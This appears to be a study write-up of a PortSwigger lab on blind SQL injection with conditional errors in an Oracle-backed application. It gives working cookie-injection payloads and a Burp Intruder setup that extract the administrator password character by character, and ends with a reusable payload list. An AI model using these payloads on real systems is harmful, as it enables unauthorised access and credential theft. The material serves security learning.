## Lab Goal

Exploit a **Blind SQL Injection** vulnerability using **conditional database errors** to extract the administrator's password and log in as the `administrator` user.

---

# Vulnerability

The application uses a `TrackingId` cookie for analytics.

Example:

```http
TrackingId=RWjluM2ObnufnwfC
```

The value is concatenated into a backend SQL query.

Unlike Boolean-Based Blind SQL Injection, this application does **not** display different page content. Instead, information is leaked by observing whether the database throws an error.

---

# Discovery

Adding a single quote:

```sql
'
```

Result:

```
500 Internal Server Error
```

This confirms that the `TrackingId` cookie is vulnerable to SQL Injection.

---

# Identifying the Database

First, comment out the remainder of the query:

```sql
'--
```

Then verify whether the backend database is Oracle.

Payload:

```sql
'||(SELECT '' FROM dual)||'
```

The payload executed successfully, confirming that the backend database is:

```
Oracle
```

---

# Confirming Conditional Errors

Generate an error only when a condition is TRUE.

Payload:

```sql
'||(
SELECT CASE
WHEN (1=1)
THEN TO_CHAR(1/0)
ELSE ''
END
FROM dual
)||'
```

Response:

```
500 Internal Server Error
```

Changing the condition:

```sql
1=2
```

Result:

```
200 OK
```

This confirms that:

- TRUE  → Database Error (500)
- FALSE → Normal Response (200)

This is the Boolean channel used to extract data.

---

# Confirming Administrator Exists

Payload:

```sql
'||(
SELECT CASE
WHEN (
EXISTS(
SELECT 1
FROM users
WHERE username='administrator'
)
)
THEN TO_CHAR(1/0)
ELSE ''
END
FROM dual
)||'
```

Response:

```
500 Internal Server Error
```

Therefore:

```
administrator user exists.
```

---

# Finding Password Length

Payload:

```sql
'||(
SELECT CASE
WHEN (
(
SELECT LENGTH(password)
FROM users
WHERE username='administrator'
)=20
)
THEN TO_CHAR(1/0)
ELSE ''
END
FROM dual
)||'
```

Response:

```
500 Internal Server Error
```

Therefore:

```
Password length = 20
```

---

# Extracting Password Characters

Oracle uses:

```sql
SUBSTR()
```

to retrieve individual characters.

Example:

```sql
'||(
SELECT CASE
WHEN (
SUBSTR(
(
SELECT password
FROM users
WHERE username='administrator'
),
1,
1
)='a'
)
THEN TO_CHAR(1/0)
ELSE ''
END
FROM dual
)||'
```

This payload was sent to **Burp Intruder**.

The first discovered character was:

```
w
```

---

# Automating Extraction

Payload:

```sql
'||(
SELECT CASE
WHEN (
SUBSTR(
(
SELECT password
FROM users
WHERE username='administrator'
),
§1§,
1
)='§a§'
)
THEN TO_CHAR(1/0)
ELSE ''
END
FROM dual
)||'
```

---

## Burp Intruder Configuration

### Attack Type

```
Cluster Bomb
```

---

### Payload Set 1

Character position:

```
1 → 20
```

---

### Payload Set 2

Characters:

```
a-z

0-9
```

---

### Result

Responses with:

```
500 Internal Server Error
```

indicate that the tested character is correct.

After extracting every character, the administrator password was recovered.

Use the credentials to log in as:

```
administrator
```

and complete the lab.

---

# Why It Works

The payload intentionally causes a division-by-zero error:

```sql
TO_CHAR(1/0)
```

If the condition is TRUE:

```
Division by zero
↓

HTTP 500
```

If the condition is FALSE:

```
ELSE ''

↓

HTTP 200
```

The HTTP status code becomes the information channel used to recover secret data.

---

# Attack Workflow

```text
Find SQL Injection

        ↓

Identify Oracle

        ↓

Create Conditional Error

        ↓

Verify User Exists

        ↓

Find Password Length

        ↓

Extract Password Character by Character

        ↓

Login as Administrator
```

---

# Oracle Functions Used

Check existence:

```sql
EXISTS()
```

Length:

```sql
LENGTH()
```

Substring:

```sql
SUBSTR()
```

Conditional logic:

```sql
CASE WHEN
```

Generate database error:

```sql
TO_CHAR(1/0)
```

Oracle dummy table:

```sql
dual
```

---

# Key Learning Points

- Conditional errors are another form of Blind SQL Injection.
- Oracle uses `CASE WHEN` with `TO_CHAR(1/0)` to generate errors.
- `HTTP 500` represents TRUE.
- `HTTP 200` represents FALSE.
- `SUBSTR()` is used to extract data one character at a time.
- Burp Intruder can fully automate the extraction process.

---

# Bug Bounty Notes

Indicators of Conditional Error SQL Injection:

- Database errors appear only when specific conditions are true.
- Response content remains unchanged.
- HTTP status codes differ based on injected conditions.

Useful Oracle functions:

```sql
SUBSTR()

LENGTH()

EXISTS()

CASE WHEN

TO_CHAR()

dual
```

---

# Payloads Used

Detect SQL Injection:

```sql
'
```

Confirm Oracle:

```sql
'||(SELECT '' FROM dual)||'
```

Generate conditional error:

```sql
'||(
SELECT CASE
WHEN (1=1)
THEN TO_CHAR(1/0)
ELSE ''
END
FROM dual
)||'
```

Check administrator:

```sql
'||(
SELECT CASE
WHEN (
EXISTS(
SELECT 1
FROM users
WHERE username='administrator'
)
)
THEN TO_CHAR(1/0)
ELSE ''
END
FROM dual
)||'
```

Find password length:

```sql
'||(
SELECT CASE
WHEN (
(
SELECT LENGTH(password)
FROM users
WHERE username='administrator'
)=20
)
THEN TO_CHAR(1/0)
ELSE ''
END
FROM dual
)||'
```

Extract characters:

```sql
'||(
SELECT CASE
WHEN (
SUBSTR(
(
SELECT password
FROM users
WHERE username='administrator'
),
§1§,
1
)='§a§'
)
THEN TO_CHAR(1/0)
ELSE ''
END
FROM dual
)||'
```

---

# PortSwigger Lab

**Category:** Blind SQL Injection

**Technique:** Conditional Errors

**Database:** Oracle

**Injection Point:** TrackingId Cookie

**Lab:** Blind SQL injection with conditional errors